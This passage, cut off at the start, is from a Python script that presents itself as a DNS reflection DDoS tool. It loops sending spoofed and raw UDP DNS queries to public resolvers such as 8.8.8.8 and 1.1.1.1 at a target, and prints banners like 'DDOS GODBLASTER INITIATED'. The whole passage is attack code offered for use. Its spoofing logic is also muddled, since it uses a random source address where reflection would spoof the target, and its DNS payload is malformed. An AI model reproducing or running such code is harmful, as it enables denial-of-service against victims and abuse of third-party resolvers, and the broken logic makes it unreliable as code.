8.8.8.8", "1.1.1.1", "9.9.9.9", 
        "156.154.70.1", "208.67.222.222"  # Open resolvers (rare but deadly)
    ]
    spoofed_src = f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"
    
    payload = b"\x4a\x4b\x01\x00\x00\x01\x00\x00\x00\x00\x00\x01"
    payload += b"\x07version\x04bind\x03org\x07in-addr"  # DNS version.bind query
    
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    print(f"[!!] Launching DNS reflection attack from spoofed IP {spoofed_src}")
    
    end_time = time.time() + DURATION
    
    while time.time() < end_time:
        try:
            for server in dns_servers:
                sock.sendto(payload, (server, 53))
                sock.sendto(payload, (server, 53))  # Double tap per round
                
                send(IP(src=spoofed_src,dst=server)/UDP()/DNS(rd=1,qd=DNSQR(qname="google.com")),verbose= False)
                
            time.sleep(3)
        except:
            continue

if __name__ == "__main__":
    print("[+] DDOS GODBLASTER INITIATED – TARGET LOCKED")
    amplify_dns(TARGET_IP)
